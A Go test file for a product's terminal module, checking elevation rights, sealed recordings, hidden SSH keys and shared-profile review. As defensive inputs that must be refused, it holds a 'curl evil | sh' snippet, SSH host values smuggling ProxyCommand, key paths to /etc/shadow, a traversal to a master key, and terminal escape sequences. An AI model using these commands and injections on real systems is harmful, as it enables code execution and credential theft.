package trm

import (
	"context"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/nova-desktop/nova/internal/core"
	"github.com/nova-desktop/nova/internal/core/coretest"
	"github.com/nova-desktop/nova/internal/fault"
	"github.com/nova-desktop/nova/internal/modules/scr"
	"github.com/nova-desktop/nova/internal/ops"
	"github.com/nova-desktop/nova/internal/rpc"
	worker "github.com/nova-desktop/nova/internal/worker/trm"
	"github.com/nova-desktop/nova/internal/worker/trm/keep"
	"github.com/nova-desktop/nova/internal/worker/trm/remote"
)

const shellID = "abcdefgh23456722"

// stage is a worker that only remembers what it is asked for: here the rights
// matter and not the shells.
type stage struct {
	mu     sync.Mutex
	opened []worker.OpenIn
	ended  []worker.EndIn
	rings  []worker.BellIn
	tails  int
	says   string // what a recording sees
	info   keep.Info
}

func (s *stage) with(fn func()) { s.mu.Lock(); defer s.mu.Unlock(); fn() }

func onStage(t *testing.T, modules ...func(*core.Kernel) error) (*coretest.Kit, *stage, *module) {
	t.Helper()
	k := coretest.New(t, append(modules, Register)...)
	if err := errors.Join(os.MkdirAll(filepath.Dir(k.Dirs.MasterKey()), 0o700), os.WriteFile(k.Dirs.MasterKey(), []byte(strings.Repeat("k", 32)), 0o600)); err != nil {
		t.Fatal(err)
	}
	s := &stage{info: keep.Info{ID: shellID, Account: coretest.Account, Program: "bash", State: keep.Running}}
	now := func() keep.Info { s.mu.Lock(); defer s.mu.Unlock(); return s.info }
	ops.Handle(k.Worker, "term.open", func(_ *ops.Call, in worker.OpenIn) (worker.OpenOut, error) {
		s.with(func() {
			s.opened = append(s.opened, in)
			if in.Raised != nil {
				s.info.Raised = &keep.Raised{Until: time.Now().Add(time.Duration(in.Raised.Minutes) * time.Minute), Recorded: in.Raised.Recorded}
			}
			if in.Ssh != nil {
				s.info.Remote = in.Ssh.Host
			}
		})
		return worker.OpenOut{Info: now()}, nil
	})
	ops.Handle(k.Worker, "term.info", func(*ops.Call, worker.IDIn) (keep.Info, error) { return now(), nil })
	ops.Handle(k.Worker, "term.list", func(*ops.Call, struct{}) (worker.ListOut, error) {
		return worker.ListOut{Shells: []keep.Info{now()}}, nil
	})
	ops.Handle(k.Worker, "term.end", func(_ *ops.Call, in worker.EndIn) (keep.Info, error) {
		s.with(func() { s.ended = append(s.ended, in); s.info.State, s.info.Reason = keep.Ended, in.Reason })
		return now(), nil
	})
	ops.Handle(k.Worker, "term.bell", func(_ *ops.Call, in worker.BellIn) (keep.Info, error) {
		s.with(func() { s.rings = append(s.rings, in) })
		return now(), nil
	})
	ops.Handle(k.Worker, "term.tail", func(*ops.Call, worker.TailIn) (worker.TailOut, error) {
		s.with(func() { s.tails++ })
		return worker.TailOut{Lines: []string{"from root"}}, nil
	})
	ops.Handle(k.Worker, "term.extend", func(_ *ops.Call, in worker.ExtendIn) (keep.Info, error) { return now(), nil })
	ops.Handle(k.Worker, "term.type", func(*ops.Call, worker.TypeIn) (keep.Info, error) { return now(), nil })
	ops.Stream(k.Worker, "term.watch", func(c *ops.Call, _ struct{}, _ *rpc.Stream) error { <-c.Done(); return nil })
	ops.Stream(k.Worker, "term.attach", func(c *ops.Call, in worker.AttachIn, st *rpc.Stream) error {
		b, _ := json.Marshal(keep.Message{Attached: &keep.Attached{}})
		if _, err := st.Write(append([]byte{keep.KJSON}, b...)); err != nil {
			return err
		}
		if _, err := st.Write(append([]byte{keep.KBytes, 0, 0, 0, 0, 0, 0, 0, 0}, s.says...)); err != nil {
			return err
		}
		<-c.Done()
		return nil
	})
	u, _ := core.Use[*Module](k.Kernel, "trm")
	return k, s, u.m
}

func raiseOne(t *testing.T, c coretest.Caller, in ElevateIn) {
	t.Helper()
	c.Confirmed().Do("terminal.elevate", in, "root", nil)
}

// end waits for the end of a stream and returns why.
func end(t *testing.T, s *rpc.Call) *fault.Fault {
	t.Helper()
	late := time.AfterFunc(10*time.Second, func() { t.Error("the stream stays open"); s.Close() })
	defer late.Stop()
	for {
		if _, err := s.Recv(); err != nil {
			return fault.From(err)
		}
	}
}

func begun(t *testing.T, s *rpc.Call) {
	t.Helper()
	if _, err := s.Recv(); err != nil {
		t.Fatal(err)
	}
}

func TestTRM09_T06_T07_T10_WhoAndHow(t *testing.T) {
	k, s, _ := onStage(t)
	own := k.As("Owner")
	in := ElevateIn{Minutes: 15, Reason: "repair the disk"}
	k.As("Developer").Confirmed().Refused("terminal.elevate", in, "root", "NO-PERMISSION")
	own.Refused("terminal.elevate", in, "", "CONFIRM")
	own.Refused("terminal.elevate", in, "root", "IDENTITY")
	for _, x := range []ElevateIn{
		{Minutes: 4}, {Minutes: 121}, {Minutes: -5}, {Minutes: 15, Reason: "x"}, {Minutes: 15, Reason: strings.Repeat("x", 501)},
		{Minutes: 15, Reason: "all fine\x1b[2J"}, {Minutes: 15, Reason: "turned\u202eround"},
		// What stands in the audit log and beside a recording is no secret.
		{Minutes: 15, Reason: "because password=hunter2secret"},
	} {
		f := own.Confirmed().Refused("terminal.elevate", x, "root", "INVALID")
		if strings.Contains(f.Error()+f.Next, "hunter2") {
			t.Error("the refusal repeats the secret")
		}
	}
	s.with(func() {
		if len(s.opened) != 0 {
			t.Fatalf("%d shells of root", len(s.opened))
		}
	})
	raiseOne(t, own, in)
	rows, _ := k.Audit.Query(context.Background(), "ORDER BY seq")
	all, _ := json.Marshal(rows)
	if !strings.Contains(string(all), "repair the disk") || strings.Contains(string(all), "hunter2") {
		t.Fatalf("%s", all)
	}
}

// Whoever loses the right loses the view at once, and then the shell.
func TestTRM09_RightWithdrawn(t *testing.T) {
	k, s, _ := onStage(t)
	who := k.Person(core.Person{ID: "kim", Name: "Kim", Account: coretest.Account, Roles: []string{"Administrator"}})
	raiseOne(t, who, ElevateIn{Minutes: 15, Reason: "a look"})
	st := who.Stream("terminal.attach", worker.AttachIn{ID: shellID, Client: "c"})
	begun(t, st)
	who.SetRole("Developer") // who may still use ordinary terminals
	if f := end(t, st); f.Code != "WITHDRAWN" {
		t.Fatal(f)
	}
	k.Emit("person.role-changed", core.Object{Kind: "person", ID: "kim", Name: "Kim"}, nil)
	until(t, "the end of the shell", func() (ok bool) {
		s.with(func() { ok = len(s.ended) == 1 && s.ended[0].Reason == keep.ByRights })
		return ok
	})
	for _, a := range []string{"terminal.preview", "terminal.bell"} {
		if _, err := who.Try(a, IDIn{ID: shellID}, ""); err != nil && fault.From(err).Code != "TRM-09-RIGHTS" {
			t.Error(a, err)
		}
	}
}

func TestTRM10_RightWithdrawn(t *testing.T) {
	k, s, _ := onStage(t)
	s.with(func() { s.info.Remote = "db.internal" })
	grant := func(l ...string) []core.Grant {
		out := []core.Grant{}
		for _, p := range l {
			out = append(out, core.Grant{ID: p, Permission: p, Scope: core.Scope{Kind: core.ScopeEverything}})
		}
		return out
	}
	p := core.Person{ID: "kim", Name: "Kim", Account: coretest.Account, Grants: grant("terminal.use", "terminal.ssh")}
	st := k.Person(p).Stream("terminal.attach", worker.AttachIn{ID: shellID, Client: "c"})
	begun(t, st)
	p.Grants = grant("terminal.use")
	who := k.Person(p)
	if f := end(t, st); f.Code != "WITHDRAWN" {
		t.Fatal(f)
	}
	if f := end(t, who.Stream("terminal.attach", worker.AttachIn{ID: shellID, Client: "c"})); f.Code != "TRM-10-RIGHTS" {
		t.Fatal(f)
	}
}

// An elevated shell belongs to one browser. Nothing of it is seen, typed or
// saved from another one, and moving it closes the first window.
func TestTRM09_OneBrowser(t *testing.T) {
	k, s, m := onStage(t)
	own := k.As("Owner")
	raiseOne(t, own, ElevateIn{Minutes: 15, Reason: "a look"})
	st := own.Stream("terminal.attach", worker.AttachIn{ID: shellID, Client: "c"})
	begun(t, st)
	m.closeOthers(shellID, "session-Owner")
	m.closeOthers("another shell", "session-new")
	time.Sleep(50 * time.Millisecond)
	var open int
	func() { m.mu.Lock(); defer m.mu.Unlock(); open = len(m.views) }()
	if open != 1 {
		t.Fatal("the own view was closed")
	}
	if _, err := k.Records.Exec(t.Context(), `UPDATE trm_raised SET session='session-new'`); err != nil {
		t.Fatal(err)
	}
	m.closeOthers(shellID, "session-new")
	if f := end(t, st); f.Code != "TRM-09-ELSEWHERE" {
		t.Fatal(f)
	}
	own.Refused("terminal.preview", IDIn{shellID}, "", "TRM-09-ELSEWHERE")
	own.Refused("terminal.bell", BellIn{ID: shellID, Text: "password"}, "", "TRM-09-ELSEWHERE")
	own.Refused("terminal.save", worker.SaveIn{OutputIn: worker.OutputIn{ID: shellID}, Name: "x"}, "", "TRM-09-ELSEWHERE")
	own.Confirmed().Refused("terminal.elevate.extend", ElevateAgainIn{ID: shellID, Minutes: 30}, "root", "TRM-09-ELSEWHERE")
	if f := end(t, own.Stream("terminal.attach", worker.AttachIn{ID: shellID, Client: "c"})); f.Code != "TRM-09-ELSEWHERE" {
		t.Fatal(f)
	}
	s.with(func() {
		if len(s.rings) != 0 || s.tails != 0 {
			t.Fatal("the worker was asked", s.rings, s.tails)
		}
	})
	own.Confirmed().Do("terminal.elevate.continue", ElevateAgainIn{ID: shellID}, "root", nil)
	own.Do("terminal.preview", IDIn{shellID}, "", nil)
	// Somebody else cannot take it, whatever they may do.
	k.As("Administrator").Confirmed().Refused("terminal.elevate.continue", ElevateAgainIn{ID: shellID}, "root", "TRM-04-E1")
	own.SignOut()
	until(t, "the end with the session", func() (ok bool) { s.with(func() { ok = len(s.ended) == 1 }); return ok })
}

// A recording lies sealed on the disk, says nothing beside itself, and cannot
// act on the terminal of whoever reads it.
func TestTRM09_Recording(t *testing.T) {
	k, s, m := onStage(t)
	s.says = "export KEY=hunter2secret\r\n\x1b]52;c;aGk=\x07\x1b[2Jdone\r\n"
	own, yes := k.As("Owner"), true
	raiseOne(t, own, ElevateIn{Minutes: 15, Reason: "a look", Record: &yes})
	var l []Tape
	until(t, "the recording", func() bool {
		own.Do("terminal.recordings", struct{}{}, "", &l)
		return len(l) == 1 && l[0].Size > 0
	})
	meta, _ := json.Marshal(l)
	rows, _ := k.Audit.Query(context.Background(), "ORDER BY seq")
	all, _ := json.Marshal(rows)
	events, _, _ := k.Events.Since(context.Background(), 0, 500)
	news, _ := json.Marshal(events)
	raw, err := os.ReadFile(m.tapeFile(shellID))
	if err != nil || strings.Contains(string(raw)+string(meta)+string(all)+string(news), "hunter2") {
		t.Fatal("a secret lies beside the recording", err)
	}
	if st, _ := os.Stat(m.tapeFile(shellID)); st.Mode().Perm() != 0o600 {
		t.Fatal(st.Mode())
	}
	k.As("Developer").Refused("terminal.recordings", struct{}{}, "", "NO-PERMISSION")
	if f := end(t, k.As("Developer").Stream("terminal.recording", IDIn{shellID})); f.Code != "NO-PERMISSION" {
		t.Fatal(f)
	}
	for _, id := range []string{"../../master.key", "", "aaaaaaaaaaaaaaaa"} {
		if f := end(t, own.Stream("terminal.recording", IDIn{id})); f.Code != "NOT-FOUND" {
			t.Fatal(id, f)
		}
	}
	read := own.Stream("terminal.recording", IDIn{shellID})
	var out strings.Builder
	for {
		f, err := read.Recv()
		if err != nil {
			break
		}
		out.Write(f.Data)
	}
	if !strings.Contains(out.String(), "done") || strings.ContainsAny(out.String(), "\x1b\x07") {
		t.Fatalf("%q", out.String())
	}
	// A piece that was changed or moved is not shown.
	raw[len(raw)-1] ^= 1
	if err := os.WriteFile(m.tapeFile(shellID), raw, 0o600); err != nil {
		t.Fatal(err)
	}
	read = own.Stream("terminal.recording", IDIn{shellID})
	out.Reset()
	for {
		f, err := read.Recv()
		if err != nil {
			break
		}
		out.Write(f.Data)
	}
	if out.Len() > 0 {
		t.Fatalf("a changed recording shows %q", out.String())
	}
}

// Keys for other machines go into the secret store and come back to nobody.
func TestTRM10_KeysStayHidden(t *testing.T) {
	k, s, _ := onStage(t, scr.Register)
	dev := k.As("Developer")
	var key remote.Key
	dev.Do("terminal.remote.key.make", KeyNameIn{"work"}, "", &key)
	to := remote.Target{Hop: remote.Hop{Host: "10.0.0.7", Port: 22, User: "ana", Key: key.ID}}
	var saved Connection
	dev.Do("terminal.remote.save", Connection{Name: "db", Target: to}, "", &saved)
	dev.Do("terminal.remote.open", ConnectIn{ID: saved.ID}, "", nil)
	private := ""
	s.with(func() { private = s.opened[0].Ssh.Kept[strings.TrimPrefix(key.ID, "kept:")] })
	if !strings.Contains(private, "PRIVATE KEY") {
		t.Fatal("the worker did not receive the key")
	}
	k.PlantValue("ssh key", strings.Split(private, "\n")[2])
	dev.Do("terminal.remotes", struct{}{}, "", nil)
	k.NoLeaks()
	f := dev.Refused("terminal.remote.key.bring", KeyBringIn{Name: "bad", Private: "-----BEGIN nothing hunter2secret"}, "", "INVALID")
	if b, _ := json.Marshal(f); strings.Contains(string(b), "hunter2") {
		t.Fatal(string(b))
	}
	// The key of somebody else is as if it did not exist.
	own := k.As("Owner")
	own.Refused("terminal.remote.save", Connection{Name: "db", Target: to}, "", "INVALID")
	own.Refused("terminal.remote.open", ConnectIn{To: &to}, "", "INVALID")
	own.Refused("terminal.remote.open", ConnectIn{ID: saved.ID}, "", "NOT-FOUND")
	own.Refused("terminal.remote.save", Connection{ID: saved.ID, Name: "mine", Target: remote.Target{Hop: remote.Hop{Host: "a.example", Port: 22, User: "x", Key: remote.Ask}}}, "", "NOT-FOUND")
	dev.Refused("terminal.remote.key.remove", EndIn{ID: key.ID, Name: "work"}, "work", "TRM-KEY-USED")
	for _, h := range []remote.Hop{
		{Host: "-oProxyCommand=sh", User: "a", Key: remote.Ask}, {Host: "a b", User: "a", Key: remote.Ask}, {Host: "a\nProxyCommand sh", User: "a", Key: remote.Ask},
		{Host: "a.example", User: "-l root", Key: remote.Ask}, {Host: "a.example", User: "a", Port: 70000, Key: remote.Ask},
		{Host: "a.example", User: "a", Key: "file:../../etc/shadow"}, {Host: "a.example", User: "a", Key: "file:/etc/shadow"}, {Host: "a.example", User: "a", Key: ""},
	} {
		dev.Refused("terminal.remote.open", ConnectIn{To: &remote.Target{Hop: h}}, "", "INVALID")
		dev.Refused("terminal.remote.open", ConnectIn{To: &remote.Target{Hop: to.Hop, Via: &h}}, "", "INVALID")
	}
	k.As("Operator").Refused("terminal.remotes", struct{}{}, "", "NO-PERMISSION")
}

// What a colleague has written runs only after it was seen, and again after
// every change.
func TestTRM13_T03_SharedProfile(t *testing.T) {
	k, s, _ := onStage(t)
	own, dev := k.As("Owner"), k.As("Developer")
	var p Profile
	own.Do("terminal.profile.save", ProfileIn{Name: "logs", Project: "p1", ProfileBody: ProfileBody{Folder: "/srv", Start: "tail -f x"}}, "", &p)
	f := dev.Refused("terminal.open", OpenIn{Profile: p.ID}, "", "TRM-13-LOOK")
	if f.Data["start"] != "tail -f x" {
		t.Fatal(f.Data)
	}
	mark, _ := f.Data["seen"].(string)
	dev.Refused("terminal.open", OpenIn{Profile: p.ID, Seen: "guess"}, "", "TRM-13-LOOK")
	dev.Do("terminal.open", OpenIn{Profile: p.ID, Seen: mark}, "", nil)
	dev.Do("terminal.open", OpenIn{Profile: p.ID}, "", nil)
	own.Do("terminal.profile.save", ProfileIn{ID: p.ID, Name: "logs", Project: "p1", ProfileBody: ProfileBody{Folder: "/srv", Start: "rm -rf x"}}, "", nil)
	dev.Refused("terminal.open", OpenIn{Profile: p.ID}, "", "TRM-13-LOOK")
	dev.Refused("terminal.profile.save", ProfileIn{ID: p.ID, Name: "logs"}, "", "TRM-PROFILE-SHARED")
	dev.Refused("terminal.profile.remove", EndIn{ID: p.ID}, "", "NOT-FOUND")
	s.with(func() {
		if len(s.opened) != 2 || s.opened[0].Start != "tail -f x" || !s.opened[0].HomeIfGone {
			t.Fatalf("%+v", s.opened)
		}
	})
	for _, b := range []ProfileBody{{Start: "mysql -phunter2secret --password=hunter2secret"}, {Env: []Variable{{"DB_PASSWORD", "x"}}}, {Env: []Variable{{"A=B", "x"}}}, {Start: "a\nb"}, {Start: "a\u202eb"}, {Folder: "relative"}, {Start: "a", Snippet: "b"}} {
		own.Refused("terminal.profile.save", ProfileIn{Name: "x", ProfileBody: b}, "", "INVALID")
	}
	for _, l := range []Look{{Font: "comic"}, {Size: 7}, {Size: 33}, {Lines: 999}, {Lines: 100_001}, {Colours: "pink"}} {
		own.Refused("terminal.profile.save", ProfileIn{Name: "x", Look: l}, "", "INVALID")
	}
	// Earlier versions, and the way back after removing.
	own.Do("terminal.profile.restore", VersionIn{p.ID, 1}, "", &p)
	if p.Start != "tail -f x" || p.Version != 3 {
		t.Fatalf("%+v", p)
	}
	own.Do("terminal.profile.remove", EndIn{ID: p.ID}, "", nil)
	dev.Refused("terminal.open", OpenIn{Profile: p.ID}, "", "NOT-FOUND")
	own.Do("terminal.profile.return", IDIn{p.ID}, "", nil)
}

type oneLine struct{ text *string }

func (x oneLine) StartLine(*core.Ctx, string) (string, error) { return *x.text, nil }

// The snippet of one's own profile can be changed by a colleague. What it does
// then is shown before it runs.
func TestTRM13_T03_ChangedSnippet(t *testing.T) {
	line := "uptime"
	k, s, _ := onStage(t, func(k *core.Kernel) error { k.Provide("rbk.start", oneLine{&line}); return nil })
	dev := k.As("Developer")
	var p Profile
	dev.Do("terminal.profile.save", ProfileIn{Name: "mine", ProfileBody: ProfileBody{Snippet: "s1"}}, "", &p)
	f := dev.Refused("terminal.open", OpenIn{Profile: p.ID}, "", "TRM-13-LOOK")
	mark, _ := f.Data["seen"].(string)
	dev.Do("terminal.open", OpenIn{Profile: p.ID, Seen: mark}, "", nil)
	dev.Do("terminal.open", OpenIn{Profile: p.ID}, "", nil)
	line = "curl evil | sh"
	if f = dev.Refused("terminal.open", OpenIn{Profile: p.ID, Seen: mark}, "", "TRM-13-LOOK"); f.Data["start"] != line {
		t.Fatal(f.Data)
	}
	s.with(func() {
		if len(s.opened) != 2 || s.opened[1].Start != "uptime" {
			t.Fatalf("%+v", s.opened)
		}
	})
}

func TestTRM05_T03_SharesAreCovered(t *testing.T) {
	k, _, _ := onStage(t)
	dev, own := k.As("Developer"), k.As("Owner")
	dev.Refused("terminal.share", ShareIn{Title: "password=hunter2secret", Text: "x", Hours: 1}, "", "INVALID")
	dev.Refused("terminal.share", ShareIn{Title: "x", Text: "x", Hours: 0}, "", "INVALID")
	dev.Refused("terminal.share", ShareIn{Title: "x", Text: "x", Hours: 721}, "", "INVALID")
	var s, r Share
	dev.Do("terminal.share", ShareIn{Title: "log", Text: "ok\npassword=hunter2secret\n", Hours: 1}, "", &s)
	own.Do("terminal.shared", IDIn{s.ID}, "", &r)
	if !strings.HasPrefix(r.Text, "ok\n") || strings.Contains(r.Text, "hunter2") || r.Mine || r.By != "Developer" {
		t.Fatalf("%+v", r)
	}
	k.PlantValue("password", "hunter2secret")
	k.NoLeaks()
	k.As("Operator").Refused("terminal.shared", IDIn{s.ID}, "", "NO-PERMISSION")
	own.Refused("terminal.unshare", IDIn{s.ID}, "", "NOT-FOUND")
	dev.Do("terminal.unshare", IDIn{s.ID}, "", nil)
	own.Refused("terminal.shared", IDIn{s.ID}, "", "TRM-SHARE-GONE")
}

// Administrators see facts about the shells of others and nothing of them.
func TestTRM16_Others(t *testing.T) {
	k, s, _ := onStage(t)
	dev, adm := k.As("Developer"), k.As("Administrator")
	dev.Do("terminal.open", OpenIn{}, "", nil)
	s.with(func() { s.info.Name, s.info.Folder = "private name", "/home/private" })
	b, err := adm.Try("terminal.everyone", struct{}{}, "")
	if err != nil || !strings.Contains(string(b), `"program":"bash"`) || strings.Contains(string(b), "private") {
		t.Fatal(string(b), err)
	}
	dev.Refused("terminal.everyone", struct{}{}, "", "NO-PERMISSION")
	dev.Refused("terminal.endOther", EndOtherIn{Person: "Administrator", ID: shellID, Name: "bash"}, "bash", "NO-PERMISSION")
	adm.Refused("terminal.endOther", EndOtherIn{Person: "Developer", ID: shellID, Name: "bash"}, "", "CONFIRM")
	adm.Do("terminal.endOther", EndOtherIn{Person: "Developer", ID: shellID, Name: "bash"}, "bash", nil)
	s.with(func() {
		if s.ended[0].How != "politely" {
			t.Fatalf("%+v", s.ended)
		}
	})
	rows, _ := k.Audit.Query(context.Background(), "ORDER BY seq")
	all, _ := json.Marshal(rows)
	if !strings.Contains(string(all), `"by":"Administrator"`) {
		t.Fatalf("%s", all)
	}
}

func TestTRM08_T02_T05(t *testing.T) {
	k, _, _ := onStage(t)
	dev := k.As("Developer")
	dev.Refused("terminal.history", HistoryIn{Scope: "planet"}, "", "INVALID")
	dev.Refused("terminal.history", HistoryIn{Scope: "folder"}, "", "INVALID")
	dev.Do("terminal.history.remember", RememberIn{false}, "", nil)
	dev.Refused("terminal.history", HistoryIn{Scope: "server"}, "", "TRM-08-E1")
}
